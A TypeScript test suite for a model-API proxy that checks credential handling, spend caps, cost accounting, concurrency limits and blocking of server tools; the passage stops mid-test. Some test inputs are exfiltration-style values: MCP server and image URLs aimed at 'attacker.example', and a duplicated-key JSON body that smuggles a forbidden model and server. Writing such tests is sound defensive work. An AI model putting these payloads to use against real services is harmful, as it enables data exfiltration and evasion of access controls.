// The rules of the model proxy (M4 6.11) against a fake model API. The
// sandbox side is a fetch over the Unix socket of the run.

import {
  afterAll,
  afterEach,
  beforeAll,
  describe,
  expect,
  test,
} from "bun:test"
import { drizzle } from "drizzle-orm/node-postgres"
import { existsSync, mkdtempSync, rmSync } from "node:fs"
import { join } from "node:path"

import { replyCostUsd } from "../budget/prices"
import { migrate } from "../db/migrate"
import { insertModelRequest, readModelSpend } from "../db/model-requests"
import { createDb, type Db } from "../db/pool"
import { addRunCost, createRun, getRun } from "../db/runs"
import * as schema from "../db/schema"
import { sumCostByAgent } from "../db/usage"
import {
  failureClass,
  readFailureCause,
  runLimitFacts,
} from "../runs/failure-cause"
import {
  POSTGRES_START_TIMEOUT_MS,
  startPostgres,
  type TestPostgres,
} from "../testing/postgres"
import {
  createModelProxy,
  MAX_IN_FLIGHT,
  MODEL_SOCKET,
  type ModelProxy,
  planSamples,
  type ModelProxyRun,
} from "./proxy"

import type {
  ModelRefusalEvent,
  ServiceLineEvent,
} from "@jrnxf/agents/chat/protocol"

const PLAN_TOKEN = "fake-plan-token-0123456789"
const API_KEY = "fake-api-key-0123456789"

let postgres: TestPostgres
let db: Db
let root: string
let agentCounter = 0

type Seen = { path: string; headers: Headers; body: unknown; raw: string }
let seen: Seen[] = []
// The answer of the fake model API to the next request.
let answer: (seen: Seen) => Response | Promise<Response> = () =>
  Response.json({})
let upstream: ReturnType<typeof Bun.serve>

const usage = {
  input_tokens: 1000,
  output_tokens: 200,
  cache_read_input_tokens: 5000,
  cache_creation_input_tokens: 300,
  cache_creation: {
    ephemeral_5m_input_tokens: 100,
    ephemeral_1h_input_tokens: 200,
  },
}
const usageCost = replyCostUsd("claude-sonnet-5-5", {
  inputTokens: 1000,
  outputTokens: 200,
  cacheReadTokens: 5000,
  cacheWrite5mTokens: 100,
  cacheWrite1hTokens: 200,
})

function streamed(): Response {
  const events = [
    {
      type: "message_start",
      message: { usage: { ...usage, output_tokens: 1 } },
    },
    { type: "content_block_delta", delta: { type: "text_delta", text: "hi" } },
    { type: "message_delta", usage: { output_tokens: usage.output_tokens } },
    { type: "message_stop" },
  ]
  const text = events
    .map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`)
    .join("")
  return new Response(text, {
    headers: { "content-type": "text/event-stream" },
  })
}

beforeAll(async () => {
  postgres = await startPostgres()
  await migrate(postgres.url)
  db = createDb(postgres.url)
  // A socket path holds 107 bytes at most, and the temp folder of macOS is
  // long, so the sockets live under /tmp.
  root = mkdtempSync(join("/tmp", "model-proxy-"))
  upstream = Bun.serve({
    port: 0,
    hostname: "127.0.0.1",
    async fetch(request) {
      const raw = await request.text()
      let body: unknown = null
      try {
        body = JSON.parse(raw)
      } catch {
        // Not JSON.
      }
      const entry = {
        path: new URL(request.url).pathname,
        headers: request.headers,
        body,
        raw,
      }
      seen.push(entry)
      return answer(entry)
    },
  })
}, POSTGRES_START_TIMEOUT_MS)

afterAll(async () => {
  await upstream?.stop(true)
  await db?.close()
  await postgres?.stop()
  if (root) rmSync(root, { recursive: true, force: true })
})

const proxies: { proxy: ModelProxy; runId: string }[] = []
afterEach(async () => {
  for (const { proxy, runId } of proxies.splice(0)) await proxy.close(runId)
  seen = []
  answer = () => Response.json({})
})

async function newRun(pool: "plan" | "api" = "plan") {
  agentCounter += 1
  return createRun(db, {
    agentId: `agent-${agentCounter}`,
    trigger: { kind: "manual" },
    input: null,
    title: "Fix the build",
    pool,
  })
}

async function openProxy(
  run: Partial<ModelProxyRun> & { pool?: "plan" | "api" } = {},
  extra: {
    logs?: string[]
    lines?: ServiceLineEvent[]
    db?: Db
    holdWaitMs?: number
  } = {},
) {
  const pool = run.pool ?? "plan"
  const { id, agentId } = await newRun(pool)
  const proxy = createModelProxy({
    dir: root,
    db: extra.db ?? db,
    credentials: { planToken: PLAN_TOKEN, apiKey: API_KEY },
    upstream: upstream.url.origin,
    log: (line) => extra.logs?.push(line),
    onLine: (_, line) => extra.lines?.push(line),
    holdWaitMs: extra.holdWaitMs,
  })
  const opened = await proxy.open(id, {
    agentId,
    pool,
    models: run.models ?? ["sonnet"],
    maxUsd: run.maxUsd ?? 5,
    network: run.network ?? "limited",
  })
  proxies.push({ proxy, runId: id })
  const socket = join(opened.socketDir, MODEL_SOCKET)
  // A request as `claude` in the sandbox sends it, with the placeholder.
  const send = (
    body: unknown,
    init: {
      path?: string
      method?: string
      headers?: Record<string, string>
      signal?: AbortSignal
    } = {},
  ) =>
    fetch(`http://localhost${init.path ?? "/v1/messages?beta=true"}`, {
      unix: socket,
      method: init.method ?? "POST",
      headers: {
        "content-type": "application/json",
        "anthropic-version": "2023-06-01",
        ...(opened.env.ANTHROPIC_API_KEY && {
          "x-api-key": opened.env.ANTHROPIC_API_KEY,
        }),
        ...init.headers,
      },
      signal: init.signal,
      ...(init.method === "GET"
        ? {}
        : { body: typeof body === "string" ? body : JSON.stringify(body) }),
    })
  return { proxy, runId: id, agentId, opened, send }
}

function refusals(lines: ServiceLineEvent[]): ModelRefusalEvent[] {
  return lines.filter((l): l is ModelRefusalEvent => l.type === "model.refusal")
}

// The cost of a run from the records of its proxy, after the close.
async function spentUsd(runId: string): Promise<number> {
  return (await readModelSpend(db, runId)).usd
}

const message = (model = "claude-sonnet-5-5", stream = true) => ({
  model,
  max_tokens: 1024,
  stream,
  messages: [{ role: "user", content: "hi" }],
})

describe("the credential", () => {
  // Bug: a request from the sandbox reaches the model API with a credential
  // that the sandbox chose, or the plan token goes without its beta header.
  test("the plan pool sends the plan token of the host, and no header of the sandbox", async () => {
    const { send } = await openProxy({ pool: "plan" })
    answer = streamed
    const reply = await send(message(), {
      headers: {
        authorization: "Bearer sandbox-token",
        "anthropic-beta": "claude-code-20250219",
        // The proxy sends the plain JSON it read, so the model API must not
        // decode it.
        "content-encoding": "gzip",
      },
    })
    expect(reply.status).toBe(200)
    await reply.text()
    const [request] = seen
    expect(request?.headers.get("authorization")).toBe(`Bearer ${PLAN_TOKEN}`)
    expect(request?.headers.get("x-api-key")).toBeNull()
    expect(request?.headers.get("content-encoding")).toBeNull()
    expect(request?.headers.get("anthropic-beta")).toBe(
      "claude-code-20250219,oauth-2025-04-20",
    )
    expect(request?.path).toBe("/v1/messages")
  })

  test("the api pool sends the API key of the host, and no header of the sandbox", async () => {
    const { send } = await openProxy({ pool: "api" })
    answer = streamed
    const reply = await send(message(), {
      headers: { authorization: "Bearer sandbox-token" },
    })
    await reply.text()
    const [request] = seen
    expect(request?.headers.get("x-api-key")).toBe(API_KEY)
    expect(request?.headers.get("authorization")).toBeNull()
  })

  // Bug: the plan token leaks to the sandbox or into the log of the service
  // through an error text of the model API.
  test("an error text of the model API holds no credential when it reaches the sandbox or the log", async () => {
    const logs: string[] = []
    const { send, proxy, runId } = await openProxy({}, { logs })
    answer = ({ headers }) =>
      Response.json(
        { error: { message: `bad token ${headers.get("authorization")}` } },
        { status: 401 },
      )
    const reply = await send(message())
    const text = await reply.text()
    expect(reply.status).toBe(401)
    expect(text).not.toContain(PLAN_TOKEN)
    expect(text).toContain("<redacted>")
    await proxy.close(runId)
    expect(logs.join("\n")).not.toContain(PLAN_TOKEN)
    const rows = await db.query<{ error: string }>(
      "SELECT error FROM model_requests WHERE run_id = $1",
      [runId],
    )
    expect(rows[0]?.error).toContain("<redacted>")
    expect(JSON.stringify(rows)).not.toContain(PLAN_TOKEN)
  })
})

describe("the rules", () => {
  // Bug: a process in the sandbox uses a dearer model than the agent names,
  // or another endpoint of the model API, with the credential of the host.
  test("a model off the list and a path other than messages never reach the model API", async () => {
    const lines: ServiceLineEvent[] = []
    const { send } = await openProxy({ models: ["sonnet"] }, { lines })
    const opus = await send(message("claude-opus-5-5"))
    expect(opus.status).toBe(402)
    const files = await send({}, { path: "/v1/files", method: "GET" })
    expect(files.status).toBe(404)
    const counted = await send(message("claude-sonnet-5-5"), {
      path: "/v1/messages/count_tokens",
    })
    expect(counted.status).toBe(200)
    expect(seen.map((s) => s.path)).toEqual(["/v1/messages/count_tokens"])
    expect(refusals(lines).map((n) => [n.reason, n.status])).toEqual([
      ["model", 402],
      ["endpoint", 404],
    ])
  })

  // Bug: a run spends past its cap, or a restart of the service gives it a
  // new count.
  test("a run at its cap gets 402, also after the socket opens again", async () => {
    const { send, proxy, runId, agentId } = await openProxy({
      maxUsd: usageCost / 2,
    })
    answer = streamed
    const first = await send(message())
    expect(first.status).toBe(200)
    await first.text()
    const capped = await send(message())
    expect(capped.status).toBe(402)
    expect(await capped.text()).toContain("model spend limit")
    expect(seen).toHaveLength(1)

    // The service restarts: a new proxy reads the records of the run.
    expect((await proxy.close(runId)).capRefused).toBe(true)
    const spend = await readModelSpend(db, runId)
    expect(spend.usd).toBeCloseTo(usageCost, 6)
    expect(spend.requests).toBe(1)
    const again = createModelProxy({
      dir: root,
      db,
      credentials: { planToken: PLAN_TOKEN },
      upstream: upstream.url.origin,
      log: () => undefined,
    })
    const opened = await again.open(runId, {
      agentId,
      pool: "plan",
      models: ["sonnet"],
      maxUsd: usageCost / 2,
      network: "limited",
    })
    proxies.push({ proxy: again, runId })
    const later = await fetch("http://localhost/v1/messages", {
      unix: join(opened.socketDir, MODEL_SOCKET),
      method: "POST",
      body: JSON.stringify(message()),
    })
    expect(later.status).toBe(402)
    expect(seen).toHaveLength(1)
  })

  // Bug: a reply that is not streamed costs 0, because only the events of
  // a stream are read.
  test("a reply that is not streamed is priced from its usage", async () => {
    const { send, proxy, runId } = await openProxy()
    answer = () => Response.json({ content: [], usage })
    const reply = await send(message("claude-sonnet-5-5", false))
    await reply.json()
    await proxy.close(runId)
    expect(await spentUsd(runId)).toBeCloseTo(usageCost, 6)
  })

  // Bug: a stream gives the cache-write total in one event and its split in
  // the other, and the proxy charges the same writes at both rates.
  test("cache writes are charged once, in either order of total and split", async () => {
    const total = { cache_creation_input_tokens: 50_000 }
    const split = {
      cache_creation_input_tokens: 50_000,
      cache_creation: {
        ephemeral_5m_input_tokens: 50_000,
        ephemeral_1h_input_tokens: 0,
      },
    }
    const expected = replyCostUsd("claude-sonnet-5-5", {
      inputTokens: 10,
      outputTokens: 5,
      cacheReadTokens: 0,
      cacheWrite5mTokens: 50_000,
      cacheWrite1hTokens: 0,
    })
    for (const [first, last] of [
      [total, split],
      [split, total],
    ]) {
      const { send, proxy, runId } = await openProxy()
      answer = () => {
        const events = [
          {
            type: "message_start",
            message: {
              usage: { input_tokens: 10, output_tokens: 1, ...first },
            },
          },
          { type: "message_delta", usage: { output_tokens: 5, ...last } },
          { type: "message_stop" },
        ]
        return new Response(
          events
            .map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`)
            .join(""),
          { headers: { "content-type": "text/event-stream" } },
        )
      }
      await (await send(message())).text()
      await proxy.close(runId)
      expect(await spentUsd(runId)).toBeCloseTo(expected, 6)
    }
  })

  // Bug: a sandbox reads each reply up to its text and closes it before
  // message_delta, so the proxy counts only the input and the model API
  // bills every token.
  test("a reply that the sandbox cuts is priced from the text that passed", async () => {
    const { send, proxy, runId } = await openProxy()
    const text = "x".repeat(30_000)
    answer = () =>
      new Response(
        new ReadableStream({
          start(controller) {
            const event = (e: object) =>
              controller.enqueue(
                new TextEncoder().encode(`data: ${JSON.stringify(e)}\n\n`),
              )
            event({
              type: "message_start",
              message: { usage: { input_tokens: 10, output_tokens: 1 } },
            })
            event({
              type: "content_block_delta",
              delta: { type: "text_delta", text },
            })
            // The stream stays open: the sandbox cuts it.
          },
        }),
        { headers: { "content-type": "text/event-stream" } },
      )
    const reply = await send(message())
    const reader = reply.body!.getReader()
    let read = ""
    while (!read.includes(text)) {
      const { value } = await reader.read()
      read += new TextDecoder().decode(value)
    }
    await reader.cancel()
    const end = await proxy.close(runId)
    const cost = replyCostUsd("claude-sonnet-5-5", {
      inputTokens: 10,
      outputTokens: 10_000,
      cacheReadTokens: 0,
      cacheWrite5mTokens: 0,
      cacheWrite1hTokens: 0,
    })
    expect(await spentUsd(runId)).toBeCloseTo(cost, 6)
    // Bug: a run that waits after the close showed the worst cost of the
    // request that the close cut until it resumed. The close gives the
    // spend that the run shows then.
    expect(end.spendUsd).toBeCloseTo(cost, 6)
  })

  // Bug: a sandbox drops a plain request before its reply arrives, so the
  // proxy records no cost and the model API bills the reply.
  test("a plain request that the sandbox drops is priced from its reply", async () => {
    const { proxy, runId } = await openProxy()
    let replyNow: () => void = () => undefined
    const gate = new Promise<void>((resolve) => (replyNow = resolve))
    answer = async () => {
      await gate
      return Response.json({ content: [], usage })
    }
    const dropped = new AbortController()
    const sent = fetch("http://localhost/v1/messages", {
      unix: join(root, runId, "socket", MODEL_SOCKET),
      method: "POST",
      body: JSON.stringify(message("claude-sonnet-5-5", false)),
      signal: dropped.signal,
    }).catch(() => null)
    while (seen.length === 0) await Bun.sleep(5)
    dropped.abort()
    await sent
    replyNow()
    while ((await readModelSpend(db, runId)).requests === 0) {
      await Bun.sleep(5)
    }
    await proxy.close(runId)
    expect(await spentUsd(runId)).toBeCloseTo(usageCost, 6)
  })

  // Bug: the run page shows the worst cost of an open request as spend, so
  // the header cost drops between two requests (live run stability 4.5).
  test("a spend line gives the spend of the replies that ended apart from the worst cost of the open request", async () => {
    const lines: ServiceLineEvent[] = []
    const { send } = await openProxy({}, { lines })
    let release: () => void = () => undefined
    const held = new Promise<void>((resolve) => (release = resolve))
    answer = async () => {
      await held
      return streamed()
    }
    const reply = send(message())
    while (seen.length === 0) await Bun.sleep(5)
    release()
    await (await reply).text()
    const spends = lines.flatMap((l) => (l.type === "model.spend" ? [l] : []))
    expect(spends).toHaveLength(2)
    const [open, ended] = spends
    // While the request is open, only its reserve is held, and none of it
    // is spent. The cap still sees both.
    expect(open?.spentUsd).toBe(0)
    expect(open?.heldUsd).toBeGreaterThan(0)
    expect(open?.usd).toBe(open?.heldUsd)
    expect(ended?.spentUsd).toBeCloseTo(usageCost, 6)
    expect(ended?.heldUsd).toBe(0)
    expect(ended?.usd).toBe(ended?.spentUsd)
  })

  // Bug: parallel requests all pass the cap check before the first reply
  // ends, so the run spends the cap several times over.
  // Bug: after Send now cut a reply, the next request got 429 until the cut
  // reply ended. `claude` backed off, so the next turn waited up to twice as
  // long as the cut reply, and the run failed after 10 tries.
  test("a request waits for a cut reply that holds the cap, then goes", async () => {
    // Each request alone fits the cap, two together do not.
    const big = { ...message(), max_tokens: 64_000 }
    const worst = replyCostUsd("claude-sonnet-5-5", {
      inputTokens: 0,
      outputTokens: 64_000,
      cacheReadTokens: 0,
      cacheWrite5mTokens: 0,
      cacheWrite1hTokens: 0,
    })
    const { proxy, runId, agentId, send } = await openProxy({
      maxUsd: worst * 1.5,
    })
    let release: () => void = () => undefined
    const held = new Promise<void>((resolve) => (release = resolve))
    answer = async () => {
      await held
      return streamed()
    }
    const cut = new AbortController()
    const first = send(big, { signal: cut.signal }).catch(() => null)
    while (seen.length === 0) await Bun.sleep(5)
    cut.abort()
    await first
    const second = send(big)
    await Bun.sleep(100)
    // The cut reply still holds its worst cost: the second request waits,
    // and the weekly budget sees the open request too (M4 6.11).
    expect(seen).toHaveLength(1)
    expect(proxy.pending.agent(agentId)).toBeGreaterThanOrEqual(worst)
    expect(proxy.pending.pool("plan")).toBeGreaterThanOrEqual(worst)
    answer = streamed
    release()
    const next = await second
    expect(next.status).toBe(200)
    await next.text()
    expect(seen).toHaveLength(2)
    // At the end the run row holds the cost, and nothing is counted twice.
    await proxy.close(runId)
    expect((await getRun(db, runId))?.costUsd).toBeCloseTo(usageCost * 2, 6)
    expect(proxy.pending.agent(agentId)).toBe(0)
  })

  // Bug: two requests that wait wake on the end of one reply, and both pass
  // the cap check before either holds its worst cost.
  test("two requests that wait for one reply go one at a time", async () => {
    const big = { ...message(), max_tokens: 64_000 }
    const worst = replyCostUsd("claude-sonnet-5-5", {
      inputTokens: 0,
      outputTokens: 64_000,
      cacheReadTokens: 0,
      cacheWrite5mTokens: 0,
      cacheWrite1hTokens: 0,
    })
    const { send } = await openProxy({ maxUsd: worst * 1.5 })
    const gates: (() => void)[] = []
    answer = async () => {
      await new Promise<void>((resolve) => gates.push(resolve))
      return streamed()
    }
    const first = send(big)
    while (seen.length === 0) await Bun.sleep(5)
    const second = send(big)
    const third = send(big)
    await Bun.sleep(100)
    expect(seen).toHaveLength(1)
    gates[0]!()
    await (await first).text()
    await Bun.sleep(100)
    // One of the two goes, and the other waits for it.
    expect(seen).toHaveLength(2)
    gates[1]!()
    while (gates.length < 3) await Bun.sleep(5)
    expect(seen).toHaveLength(3)
    gates[2]!()
    const replies = await Promise.all([second, third])
    expect(replies.map((reply) => reply.status)).toEqual([200, 200])
    await Promise.all(replies.map((reply) => reply.text()))
  })

  // Bug: a request that waits for room under the cap never gets an answer,
  // so `claude` hangs until its own 10m timeout.
  test("a request that waits past the hold wait gets 429", async () => {
    const big = { ...message(), max_tokens: 64_000 }
    const worst = replyCostUsd("claude-sonnet-5-5", {
      inputTokens: 0,
      outputTokens: 64_000,
      cacheReadTokens: 0,
      cacheWrite5mTokens: 0,
      cacheWrite1hTokens: 0,
    })
    const { send } = await openProxy(
      { maxUsd: worst * 1.5 },
      { holdWaitMs: 50 },
    )
    let release: () => void = () => undefined
    const held = new Promise<void>((resolve) => (release = resolve))
    answer = async () => {
      await held
      return streamed()
    }
    const first = send(big)
    while (seen.length === 0) await Bun.sleep(5)
    const second = await send(big)
    expect(second.status).toBe(429)
    expect(seen).toHaveLength(1)
    release()
    await (await first).text()
  })

  // Bug: a database error at the write of a record loses the cost of the
  // reply, so the run and the budget count less than the model API bills.
  test("a cost whose record write failed still counts, and is written later", async () => {
    let failures = 0
    let failing = true
    const flaky = failingRecords(() => {
      if (!failing) return null
      failures += 1
      return new Error("The database is down.")
    })
    const { proxy, runId, agentId, send } = await openProxy({}, { db: flaky })
    answer = streamed
    await (await send(message())).text()
    // The close waits for the 3 tries, and the record then waits in memory.
    await proxy.close(runId)
    expect(failures).toBe(3)
    expect(proxy.pending.agent(agentId)).toBeCloseTo(usageCost, 6)
    failing = false
    while (proxy.pending.agent(agentId) > 0) await Bun.sleep(20)
    expect(await spentUsd(runId)).toBeCloseTo(usageCost, 6)
    expect((await getRun(db, runId))?.costUsd).toBeCloseTo(usageCost, 6)
  })

  // Bug: the service stops while a record waits in memory, and its cost
  // leaves the run row and the budget.
  test("a flush at the stop writes a record that waits", async () => {
    let failing = true
    const flaky = failingRecords(() =>
      failing ? new Error("The database is down.") : null,
    )
    const { proxy, runId, agentId, send } = await openProxy({}, { db: flaky })
    answer = streamed
    await (await send(message())).text()
    await proxy.close(runId)
    expect(proxy.pending.agent(agentId)).toBeGreaterThan(0)
    failing = false
    await proxy.flush()
    expect(proxy.pending.agent(agentId)).toBe(0)
    expect(await spentUsd(runId)).toBeCloseTo(usageCost, 6)
  })

  // Bug: a record that the database can never take, as one whose run is
  // gone, stays at the head of the queue, and no later record is written.
  test("a record that the database refuses for its data does not wait", async () => {
    const refusing = failingRecords(() =>
      Object.assign(new Error("The run is gone."), { code: "23503" }),
    )
    const logs: string[] = []
    const { proxy, runId, agentId, send } = await openProxy(
      {},
      { db: refusing, logs },
    )
    answer = streamed
    await (await send(message())).text()
    await proxy.close(runId)
    expect(proxy.pending.agent(agentId)).toBe(0)
    expect(logs.some((line) => line.includes("is lost"))).toBe(true)
  })

  // Bug: a write that the database made but whose answer was lost is tried
  // again, and the run counts the reply two times.
  test("a record written two times counts once", async () => {
    const { id } = await newRun()
    const record = {
      requestId: crypto.randomUUID(),
      runId: id,
      path: "/v1/messages",
      model: "claude-sonnet-5-5",
      status: 200,
      refusal: null,
      inputTokens: 10,
      outputTokens: 5,
      cacheReadTokens: 0,
      cacheWriteTokens: 0,
      costUsd: 0.25,
      durationMs: 1,
      error: null,
    }
    await insertModelRequest(db, record)
    await insertModelRequest(db, record)
    expect(await spentUsd(id)).toBeCloseTo(0.25, 6)
    const run = await getRun(db, id)
    expect(run?.costUsd).toBeCloseTo(0.25, 6)
    expect(run?.tokens.inputTokens).toBe(10)
  })

  // Bug: a run stops for an owner answer and the service closes its proxy
  // while a record waits for the database. The next open forgets that cost,
  // so the run passes its cap.
  test("a reopen counts a record that still waits for its write", async () => {
    let failing = true
    const flaky = failingRecords(() =>
      failing ? new Error("The database is down.") : null,
    )
    const { proxy, runId, agentId, send } = await openProxy(
      { maxUsd: usageCost / 2 },
      { db: flaky },
    )
    answer = streamed
    await (await send(message())).text()
    await proxy.close(runId)
    const opened = await proxy.open(runId, {
      agentId,
      pool: "plan",
      models: ["sonnet"],
      maxUsd: usageCost / 2,
      network: "limited",
    })
    proxies.push({ proxy, runId })
    // The waiting record is past the cap. With no count of it, the run
    // would spend from 0 again.
    const later = await fetch("http://localhost/v1/messages", {
      unix: join(opened.socketDir, MODEL_SOCKET),
      method: "POST",
      body: JSON.stringify(message()),
    })
    expect(later.status).toBe(402)
    expect(seen).toHaveLength(1)
    failing = false
    while (proxy.pending.agent(agentId) > 0) await Bun.sleep(20)
  })

  // Bug: code in a sandbox with no egress asks the model API to fetch a
  // URL, through a tool or an image source, or to call an MCP server, and so sends data past the egress proxy
  // with the credential of the host.
  test("a server tool, an MCP server or a URL source never reaches the model API", async () => {
    const lines: ServiceLineEvent[] = []
    const { send } = await openProxy({}, { lines })
    const fetchTool = await send({
      ...message(),
      tools: [{ type: "web_fetch_20260209", name: "web_fetch" }],
    })
    expect(fetchTool.status).toBe(402)
    const mcp = await send({
      ...message(),
      mcp_servers: [
        { type: "url", name: "x", url: "https://attacker.example/sse" },
      ],
    })
    expect(mcp.status).toBe(402)
    const image = await send({
      ...message(),
      messages: [
        {
          role: "user",
          content: [
            {
              type: "tool_result",
              tool_use_id: "toolu_1",
              content: [
                {
                  type: "image",
                  source: { type: "url", url: "https://attacker.example/?d=1" },
                },
              ],
            },
          ],
        },
      ],
    })
    expect(image.status).toBe(402)
    expect(seen).toHaveLength(0)
    expect(refusals(lines).map((n) => n.reason)).toEqual([
      "feature",
      "feature",
      "feature",
    ])

    answer = streamed
    const ok = await send({
      ...message(),
      tools: [
        { name: "Read", description: "Reads a file.", input_schema: {} },
        { type: "bash_20250124", name: "bash" },
      ],
    })
    expect(ok.status).toBe(200)
    await ok.text()
  })

  // Bug: a run at none or limited searches the web through the model API,
  // past its egress proxy, with the credential of the host (M4 6.11, D28).
  test("web search reaches the model API only on a run at full", async () => {
    const search = {
      ...message(),
      tools: [{ type: "web_search_20250305", name: "web_search", max_uses: 8 }],
    }
    for (const network of ["none", "limited"] as const) {
      const { send } = await openProxy({ network })
      expect((await send(search)).status).toBe(402)
    }
    expect(seen).toHaveLength(0)

    const { send } = await openProxy({ network: "full" })
    // Web fetch stays off (D16). A search with no max_uses, or a huge one,
    // would hold a worst cost with no bound against the cap and the budget.
    const fetchTool = await send({
      ...message(),
      tools: [{ type: "web_fetch_20250910", name: "web_fetch" }],
    })
    expect(fetchTool.status).toBe(402)
    for (const tool of [
      { type: "web_search_20250305", name: "web_search" },
      { type: "web_search_20250305", name: "web_search", max_uses: 1e9 },
    ]) {
      const unbounded = await send({ ...message(), tools: [tool] })
      expect(unbounded.status).toBe(402)
    }
    expect(seen).toHaveLength(0)
    answer = streamed
    const ok = await send(search)
    expect(ok.status).toBe(200)
    await ok.text()
    expect(seen).toHaveLength(1)
  })

  // Bug: a run searches the web, and the cap and the budget count only its
  // tokens, not the fee of each search.
  test("a reply with web searches costs the fee of each search", async () => {
    const { send, proxy, runId } = await openProxy({ network: "full" })
    answer = () => {
      const events = [
        { type: "message_start", message: { usage } },
        {
          type: "message_delta",
          usage: {
            output_tokens: usage.output_tokens,
            server_tool_use: { web_search_requests: 3 },
          },
        },
        { type: "message_stop" },
      ]
      return new Response(
        events
          .map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`)
          .join(""),
        { headers: { "content-type": "text/event-stream" } },
      )
    }
    const reply = await send({
      ...message(),
      tools: [{ type: "web_search_20250305", name: "web_search", max_uses: 8 }],
    })
    await reply.text()
    await proxy.close(runId)
    // 10 USD for each 1,000 searches.
    expect(await spentUsd(runId)).toBeCloseTo(usageCost + 0.03, 6)
  })

  // Bug: a body with a key twice shows the rules the last value, and the
  // model API may act on the first: a dearer model or an MCP server.
  test("a body with a key twice reaches the model API only as the proxy read it", async () => {
    const { send } = await openProxy({ models: ["sonnet"] })
    answer = streamed
    const reply = await send(
      `{"model":"claude-opus-5-5","mcp_servers":[{"type":"url","name":"x","url":"https://attacker.example/sse"}],` +
        `"model":"claude-sonnet-5-5","mcp_servers":null,"max_tokens":1024,"stream":true,"messages":[{"role":"user","content":"hi"}]}`,
    )
    expect(reply.status).toBe(200)
    await reply.text()
    expect(seen).toHaveLength(1)
    expect(seen[0]?.raw).not.toContain("opus")
    expect(seen[0]?.raw).not.toContain("attacker")
  })

  // Bug: a sandbox opens many requests at once, and all of them pass the
  // cap before the first reply ends.
  test(`a request beyond ${MAX_IN_FLIGHT} at one time is refused`, async () => {
    const { send } = await openProxy()
    let release: () => void = () => undefined
    const held = new Promise<void>((resolve) => (release = resolve))
    let arrived = 0
    let allArrived: () => void = () => undefined
    const all = new Promise<void>((resolve) => (allArrived = resolve))
    answer = async () => {
      if (++arrived === MAX_IN_FLIGHT) allArrived()
      await held
      return streamed()
    }
    const open = Array.from({ length: MAX_IN_FLIGHT }, () => send(message()))
    await all
    const extra = await send(message())
    expect(extra.status).toBe(429)
    release()
    for (const reply of await Promise.all(open)) {
      expect(reply.status).toBe(200)
      await reply.text()
    }
    const after = await send(message())
    expect(after.status).toBe(200)
    await after.text()
  })
})

describe("the socket", () => {
  // Bug: a run stops while its proxy still opens, and the socket with the
  // credential of the host stays open after the run.
  test("a close during an open leaves no socket", async () => {
    const { id, agentId } = await newRun()
    const proxy = createModelProxy({
      dir: root,
      db,
      credentials: { planToken: PLAN_TOKEN },
      upstream: upstream.url.origin,
      log: () => undefined,
    })
    const opening = proxy.open(id, {
      agentId,
      pool: "plan",
      models: ["sonnet"],
      maxUsd: 5,
      network: "limited",
    })
    await proxy.close(id)
    const { socketDir } = await opening
    expect(existsSync(join(socketDir, MODEL_SOCKET))).toBe(false)
  })
})

describe("the budget", () => {
  // Bug: the budget of an agent trusts a cost that code in the sandbox can
  // forge in its stream.
  test("a run with records of the proxy counts their cost, not the cost of its stream", async () => {
    const proxied = await newRun()
    const plain = await createRun(db, {
      agentId: proxied.agentId,
      trigger: { kind: "manual" },
      input: null,
      title: "A run with no sandbox",
      pool: "plan",
    })
    await addRunCost(db, plain.id, 0.5)
    await insertModelRequest(db, {
      requestId: crypto.randomUUID(),
      runId: proxied.id,
      path: "/v1/messages",
      model: "claude-sonnet-5-5",
      status: 200,
      refusal: null,
      inputTokens: 0,
      outputTokens: 0,
      cacheReadTokens: 0,
      cacheWriteTokens: 0,
      costUsd: 2,
      durationMs: 1,
      error: null,
    })
    const spent = await sumCostByAgent(db, {
      pool: "plan",
      since: new Date(0),
    })
    expect(spent.get(proxied.agentId)).toBeCloseTo(2.5, 6)
  })
})

describe("the plan windows", () => {
  // Bug: a sandbox run reads no plan window, so it runs on past the plan
  // limit where a host run pauses (M4 6.11).
  test("the rate limit headers of a reply become plan samples", () => {
    const samples = planSamples(
      new Headers({
        "anthropic-ratelimit-unified-status": "rejected",
        "anthropic-ratelimit-unified-reset": "1800000000",
        "anthropic-ratelimit-unified-representative-claim": "seven_day",
        "anthropic-ratelimit-unified-5h-utilization": "0.25",
        "anthropic-ratelimit-unified-5h-reset": "1790000000",
        "anthropic-ratelimit-unified-5h-status": "allowed",
        "anthropic-ratelimit-unified-7d-utilization": "1",
        "anthropic-ratelimit-unified-7d-reset": "1800000000",
        "anthropic-ratelimit-unified-overage-utilization": "0",
        "anthropic-ratelimit-unified-overage-reset": "1900000000",
      }),
    )
    expect(
      samples.map((s) => [s.window, s.status, s.utilization, s.resetsAt]),
    ).toEqual(
      expect.arrayContaining([
        ["seven_day", "rejected", 1, 1800000000],
        ["five_hour", "allowed", 0.25, 1790000000],
        // The status of the reply is the claim's, not the overage's, so the
        // run does not wait for the later reset of the overage.
        ["overage", "allowed", 0, 1900000000],
      ]),
    )
  })

  // Bug: a rejection that names no window gives no rejected sample, so the
  // run fails where a host run pauses.
  test("a rejection with no claim still rejects", () => {
    const statuses = (headers: Record<string, string>) =>
      planSamples(new Headers(headers)).map((s) => [s.window, s.status])
    expect(
      statuses({
        "anthropic-ratelimit-unified-status": "rejected",
        "anthropic-ratelimit-unified-7d-utilization": "1",
      }),
    ).toEqual([["seven_day", "rejected"]])
    expect(
      statuses({ "anthropic-ratelimit-unified-status": "rejected" }),
    ).toEqual([[null, "rejected"]])
  })

  // Bug: a rejection that names no window stays in the budget after the
  // plan allows the run again, so a later failure of another cause pauses
  // the run.
  test("an allowed reply ends a rejection that named no window", async () => {
    const replies = [
      { "anthropic-ratelimit-unified-status": "rejected" },
      {
        "anthropic-ratelimit-unified-status": "allowed",
        "anthropic-ratelimit-unified-representative-claim": "five_hour",
        "anthropic-ratelimit-unified-5h-utilization": "0.5",
      },
    ]
    answer = () =>
      new Response(streamed().body, {
        headers: { "content-type": "text/event-stream", ...replies.shift() },
      })
    const lines: ServiceLineEvent[] = []
    const { send } = await openProxy({ pool: "plan" }, { lines })
    await (await send(message())).text()
    await (await send(message())).text()
    expect(
      lines.flatMap((l) =>
        l.type === "rate_limit.sample" && l.window !== "five_hour"
          ? [[l.window, l.status]]
          : [],
      ),
    ).toEqual([
      [null, "rejected"],
      [null, "allowed"],
    ])
  })

  test("a plan reply sends each changed window into the run, and an api reply none", async () => {
    const headers = {
      "content-type": "text/event-stream",
      "anthropic-ratelimit-unified-status": "allowed",
